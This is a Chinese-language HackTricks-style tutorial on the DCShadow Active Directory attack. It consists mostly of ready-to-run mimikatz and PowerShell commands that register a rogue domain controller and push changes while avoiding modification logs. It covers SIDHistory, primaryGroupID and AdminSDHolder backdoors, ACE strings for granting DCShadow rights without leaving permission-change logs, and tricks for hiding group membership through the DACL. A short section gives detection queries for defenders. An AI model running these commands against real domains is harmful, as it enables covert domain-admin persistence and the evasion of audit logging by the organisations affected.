# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本信息

它会在 AD 中注册一个**新的域控制器**，并利用它在指定对象上**推送属性**（SIDHistory、SPN 等），**而不**留下任何与**修改**有关的**日志**。你**需要 DA**权限，并且必须位于**根域**中。\
请注意，如果使用了错误的数据，就会出现非常难看的日志。<sup>[[2]](#references)</sup>

要执行此攻击，需要运行两个 mimikatz 实例。其中一个实例将以 SYSTEM 权限启动 RPC 服务器（你需要在此处指定要执行的更改），另一个实例则用于推送这些值：

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

请注意，**`elevate::token`** 在 `mimikatz1` 会话中不起作用，因为它提升的是线程的权限，而我们需要提升的是**进程的权限**。\
你也可以选择一个“LDAP”对象：`/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

你可以由 DA 或具有以下最低权限的用户推送这些更改：

- 在**域对象**上：
  - _DS-Install-Replica_（在域中添加/删除副本）
  - _DS-Replication-Manage-Topology_（管理复制拓扑）
  - _DS-Replication-Synchronize_（复制同步）
- **Configuration 容器**中的**Sites 对象**（及其子对象）：
  - _创建子项和删除子项_
- 已注册为 DC 的**计算机对象**：
  - _WriteProperty_（不是 Write）
- **目标对象**：
  - _WriteProperty_（不是 Write）

你可以使用 [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) 向非特权用户授予这些权限（请注意，这会留下一些日志）。这比拥有 DA 权限的限制严格得多。\
例如：`Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` 这意味着，用户名为 _**student1**_ 的用户在 _**mcorp-student1**_ 计算机上登录时，拥有 针对对象 _**root1user**_ 的 DCShadow 权限。

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>使用 DCShadow 创建后门

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>滥用主要组、枚举盲点与检测

- `primaryGroupID` 是一个独立于组 `member` 列表的属性。DCShadow/DSInternals 可以直接写入该属性（例如，为 **Domain Admins** 设置 `primaryGroupID=512`），无需本机 LSASS 强制执行，但 AD 仍会将用户**移出**原组：更改 PGID 总会移除用户在先前主组中的成员身份（目标组无论是什么，行为都相同）， 因此无法保留旧的主组成员身份。<sup>[[1]](#references)</sup>
- 默认工具不允许将用户从其当前主组中移除（`ADUC`、`Remove-ADGroupMember`），因此更改 PGID 通常需要直接写入目录（DCShadow/`Set-ADDBPrimaryGroup`）。
- 成员身份报告并不一致：
  - **包含**由主组推导出的成员：`Get-ADGroupMember "Domain Admins"`、`net group "Domain Admins"`、ADUC/管理中心。
  - **不包含**由主组推导出的成员：`Get-ADGroup "Domain Admins" -Properties member`、在 ADSI Edit 中检查 `member`、`Get-ADUser <user> -Properties memberOf`。
- 如果**主组本身是嵌套组**（例如，用户的 PGID 指向 Domain Admins 中的一个嵌套组），递归检查可能会漏掉主组成员；除非递归过程明确解析主组，否则 `Get-ADGroupMember -Recursive` 或 LDAP 递归筛选器都不会返回该用户。
- DACL 技巧：攻击者可以在用户对象上对 `primaryGroupID`（或在非 AdminSDHolder 保护组上对组的 `member` 属性）设置**拒绝读取属性**权限，使大多数 PowerShell 查询无法发现实际成员身份；但 `net group` 仍会解析该成员身份。受 AdminSDHolder 保护的组会重置此类拒绝权限。

检测/监控示例：

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

交叉核对特权组：比较 `Get-ADGroupMember` 的输出与 `Get-ADGroup -Properties member` 或 ADSI Edit，以发现由 `primaryGroupID` 或隐藏属性导致的差异。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - 使用 DCShadow 授予 DCShadow 权限（不留下权限变更日志）

我们需要在末尾追加以下 ACE，并使用我们用户的 SID：<sup>[[2]](#references)</sup>

- 在域对象上：
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- 在攻击者计算机对象上：`(A;;WP;;;UserSID)`
- 在目标用户对象上：`(A;;WP;;;UserSID)`
- 在 Configuration 容器中的 Sites 对象上：`(A;CI;CCDC;;;UserSID)`

获取对象当前 ACE：`(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

在这种情况下，你需要进行**多项更改**，而不只是一次更改。在 **mimikatz1 会话**（RPC 服务器）中，每次更改都使用 **`/stack` 参数**。然后只需 **`/push`** 一次，即可应用来自恶意服务器的所有堆叠更改。

[**更多关于 DCShadow 的信息，请参阅 ired.team。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [TrustedSec - 主组行为、报告与利用实录](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [ired.team 上的 DCShadow 分析文章](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
